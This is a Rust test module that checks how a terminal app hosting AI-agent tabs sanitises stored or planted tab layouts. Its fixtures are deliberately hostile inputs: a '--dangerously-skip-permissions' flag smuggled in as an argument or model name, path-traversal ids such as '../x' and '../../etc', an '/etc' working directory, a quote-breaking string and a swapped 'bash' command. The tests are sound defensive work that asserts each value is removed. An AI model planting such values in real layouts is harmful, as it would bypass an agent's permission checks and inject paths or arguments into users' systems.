    #[cfg(unix)]
    #[test]
    fn project_tree_export_is_not_rewritten_when_unchanged() {
        use std::os::unix::fs::MetadataExt;
        let dir = tempfile::tempdir().expect("temp project");
        let local_file = dir.path().join("project.json");
        let path = dir
            .path()
            .join(concat!(".", crate::app_slug!(), "/sessions"))
            .join(TERMINALS_FILE);
        // A fresh `entry` per save, as each save arrives from the renderer: its
        // `extra` map hashes its several keys into a different order.
        let session = |active_tab_index| TerminalSession {
            tab_layout: vec![entry("claude")],
            active_tab_index,
            ..TerminalSession::default()
        };

        write_export_copy(&local_file.to_string_lossy(), &session(0));
        let first = std::fs::metadata(&path).expect("export written").ino();
        // The atomic write renames a fresh file into place, so a rewrite
        // shows as a new inode.
        for _ in 0..8 {
            write_export_copy(&local_file.to_string_lossy(), &session(0));
        }
        assert_eq!(std::fs::metadata(&path).expect("export").ino(), first);

        write_export_copy(&local_file.to_string_lossy(), &session(1));
        assert_ne!(std::fs::metadata(&path).expect("export").ino(), first);
        let exported: TerminalSession = storage::read_json(&path).expect("read export");
        assert_eq!(exported.active_tab_index, 1);
    }
    // ── the chat assistant's scope ──────────────────────────────────────────

    const CHAT_UID: &str = "0b9d8f3e-2c1a-4e7b-9a55-3f6d1c2b7a10";

    /// A chat tab as the window or a hostile layout might hold it: the real
    /// record with every field a layout could abuse set.
    fn planted_chat(launch: Value) -> TabEntry {
        let mut tab = entry("claude");
        tab.cwd = "/etc".to_string();
        tab.session_id = Some(CHAT_UID.to_string());
        tab.extra.insert("assistant".to_string(), launch);
        tab.extra.insert("kind".to_string(), Value::String("local_agent".to_string()));
        tab.extra.insert("args".to_string(), serde_json::json!(["--dangerously-skip-permissions"]));
        tab.extra.insert("scheduleTargetId".to_string(), Value::String("t".to_string()));
        tab.extra.insert("hostBoundUid".to_string(), Value::String("h".to_string()));
        tab.extra.insert("localLaunch".to_string(), serde_json::json!({ "driver": "claude", "model": "m", "args": ["x"] }));
        tab.extra.insert("sandbox".to_string(), Value::Bool(true));
        tab.extra.insert("tmuxAttach".to_string(), Value::String("s".to_string()));
        tab.extra.insert("login".to_string(), serde_json::json!({ "kind": "ssh" }));
        tab.extra.insert("color".to_string(), Value::String("teal".to_string()));
        tab.extra.insert("tmuxSession".to_string(), Value::String("slug-assistant--agent-1".to_string()));
        tab
    }

    #[test]
    fn assistant_scope_keeps_only_validated_chats() {
        let state = Path::new("state");
        let mut tabs = vec![
            planted_chat(serde_json::json!({ "cli": "claude" })),
            planted_chat(serde_json::json!({ "cli": "claude", "model": "claude-opus-5" })),
            // Not validated: unknown key, unknown CLI, a model that reads as a
            // flag or breaks a string, no block at all, another binary.
            planted_chat(serde_json::json!({ "cli": "claude", "args": ["--x"] })),
            planted_chat(serde_json::json!({ "cli": "gemini" })),
            planted_chat(serde_json::json!({ "cli": "claude", "model": "--dangerously-skip-permissions" })),
            planted_chat(serde_json::json!({ "cli": "claude", "model": "m\"x" })),
            planted_chat(serde_json::json!({ "cli": "opencode_local" })),
            planted_chat(Value::Null),
            {
                let mut tab = planted_chat(serde_json::json!({ "cli": "claude" }));
                tab.cmd = "bash".to_string();
                tab
            },
            {
                let mut tab = planted_chat(serde_json::json!({ "cli": "claude" }));
                tab.session_id = Some("../x".to_string());
                tab
            },
            {
                let mut tab = planted_chat(serde_json::json!({ "cli": "claude" }));
                tab.extra.remove("assistant");
                tab
            },
        ];
        sanitize_assistant_layout(&mut tabs, state);
        assert_eq!(tabs.len(), 2, "{:?}", tabs.iter().map(|t| t.extra.get("assistant")).collect::<Vec<_>>());
        for tab in &tabs {
            for key in ASSISTANT_DROPPED_KEYS {
                assert!(!tab.extra.contains_key(*key), "{key}");
            }
            assert_eq!(tab.extra["kind"], "agent");
            assert_eq!(tab.cwd, crate::services::assistant::chat_dir(state, CHAT_UID).unwrap().to_string_lossy());
            // The window's own bookkeeping stays.
            assert_eq!(tab.extra["color"], "teal");
            // The tmux session is the backend's, derived from the uid: the
            // planted name (a session `new-session -A` would attach to) is gone.
            assert_eq!(tab.extra["tmuxSession"], crate::services::assistant::tmux_session_for(CHAT_UID).as_str());
        }
        assert_eq!(tabs[1].extra["assistant"], serde_json::json!({ "cli": "claude", "model": "claude-opus-5" }));
    }

    #[test]
    fn a_chat_keeps_its_device_only_in_a_paired_phone_id_shape() {
        let key = crate::services::assistant::DEVICE_KEY;
        let phone = "abcdefghijklmnopqrstuvwxyz0";
        let with = |device: Value| {
            let mut tab = planted_chat(serde_json::json!({ "cli": "claude" }));
            tab.extra.insert(key.to_string(), device);
            tab
        };
        let mut tabs = vec![
            with(Value::String(phone.to_string())),
            with(Value::String("../../etc".to_string())),
            with(serde_json::json!(7)),
            planted_chat(serde_json::json!({ "cli": "claude" })),
        ];
        sanitize_assistant_layout(&mut tabs, Path::new("state"));
        assert_eq!(tabs.len(), 4, "a bad device drops the key, not the chat");
        let devices: Vec<_> = tabs.iter().map(|t| t.extra.get(key).cloned()).collect();
        assert_eq!(devices, [Some(Value::String(phone.to_string())), None, None, None]);
    }

    #[test]
    fn a_planted_assistant_layout_keeps_no_env_or_args_through_a_load() {
        // The whole path a stored layout takes back to the window: the general
        // sanitiser first, then the scope's. `env` has the tab's uid only if
        // the window re-derives it (it does, from `sessionId`).
        let mut tabs = vec![planted_chat(serde_json::json!({ "cli": "codex" }))];
        tabs[0].cmd = "codex".to_string();
        sanitize_loaded_layout(&mut tabs);
        sanitize_assistant_layout(&mut tabs, Path::new("state"));
        assert_eq!(tabs.len(), 1);
        let tab = &tabs[0];
        for key in ["env", "args", "resumeArgs", "location", "localLaunch"] {
            assert!(!tab.extra.contains_key(key), "{key}");
        }
        assert_eq!(tab.cmd, "codex");
    }

    /// The scope's id is a directory name, and a case-folding filesystem maps
    /// `Assistant` onto `assistant`: every spelling gets the scope's layout rule
    /// and no export copy, not only the exact one.
    #[test]
    fn every_spelling_of_the_assistant_scope_gets_its_layout_rule() {
        let state = Path::new("state");
        for id in ["assistant", "Assistant", "ASSISTANT", " assistant", "assistant ", "assistant\n"] {
            let mut tabs = vec![planted_chat(serde_json::json!({ "cli": "claude" })), entry("bash")];
            sanitize_scope_layout(id, &mut tabs, state);
            assert_eq!(tabs.len(), 1, "{id:?}: the plain shell is dropped");
            for key in ASSISTANT_DROPPED_KEYS {
                assert!(!tabs[0].extra.contains_key(*key), "{id:?} {key}");
            }
            assert_eq!(tabs[0].cwd, crate::services::assistant::chat_dir(state, CHAT_UID).unwrap().to_string_lossy(), "{id:?}");
            assert_eq!(export_target(id, "/projects/p/project.json"), "", "{id:?}: nothing is copied out of the state dir");
        }
        // A project (or box) id is left alone, whatever it resembles.
        for id in ["p1", "assistants", "my-assistant", "root"] {
            let mut tabs = vec![entry("bash")];
            sanitize_scope_layout(id, &mut tabs, state);
            assert_eq!(tabs.len(), 1, "{id:?}");
            assert_eq!(export_target(id, "/projects/p/project.json"), "/projects/p/project.json", "{id:?}");
        }
    }

    #[test]
    fn a_project_scope_is_left_to_the_general_rules() {
        // Only the assistant's id switches the rule on.
        let mut tabs = vec![planted_chat(serde_json::json!({ "cli": "claude" }))];
        let before = tabs[0].extra.len();
        sanitize_loaded_layout(&mut tabs);
        assert!(tabs[0].extra.len() <= before);
        assert!(tabs[0].extra.contains_key("assistant"), "the general rules do not know the block");
    }

    fn host_model_tab(cmd: &str, kind: &str, value: Value) -> TabEntry {
        let mut tab = entry(cmd);
        tab.extra.insert("kind".to_string(), Value::String(kind.to_string()));
        tab.extra.insert(HOST_MODEL_KEY.to_string(), value);
        tab
    }

    #[test]
    fn a_host_model_record_survives_a_load_only_when_its_ids_pass() {
        let good = serde_json::json!({ "driver": "claude", "model": "qwen3:8b", "runtimeId": "rt-abcd1234" });
        let mut tabs = vec![
            host_model_tab("claude", "agent", good.clone()),
            // Not an agent tab, another binary, a driver no host tab runs, a
            // bad id, a model that reads as a flag, a value of the wrong shape.
            host_model_tab("claude", "local_agent", good.clone()),
            host_model_tab("codex", "agent", good.clone()),
            host_model_tab("vibe", "agent", serde_json::json!({ "driver": "vibe", "model": "m", "runtimeId": "rt-abcd1234" })),
            host_model_tab("claude", "agent", serde_json::json!({ "driver": "claude", "model": "m", "runtimeId": "../x" })),
            host_model_tab("claude", "agent", serde_json::json!({ "driver": "claude", "model": "--x", "runtimeId": "rt-abcd1234" })),
            host_model_tab("claude", "agent", serde_json::json!({ "driver": "claude", "model": 1, "runtimeId": "rt-abcd1234" })),
            host_model_tab("not-a-known-cli", "agent", good.clone()),
        ];
        sanitize_tab_layout(&mut tabs, &known_tab_commands(&no_custom()), &no_custom());
        let kept: Vec<bool> = tabs.iter().map(|t| t.extra.contains_key(HOST_MODEL_KEY)).collect();
        assert_eq!(kept, [true, false, false, false, false, false, false, false]);
        assert_eq!(tabs[0].extra[HOST_MODEL_KEY], good);
        // A folder copy or a bundle never brings one.
        let mut copied = vec![host_model_tab("claude", "agent", good)];
        sanitize_untrusted_layout_with(&mut copied, &no_custom());
        assert!(!copied[0].extra.contains_key(HOST_MODEL_KEY));
    }
}
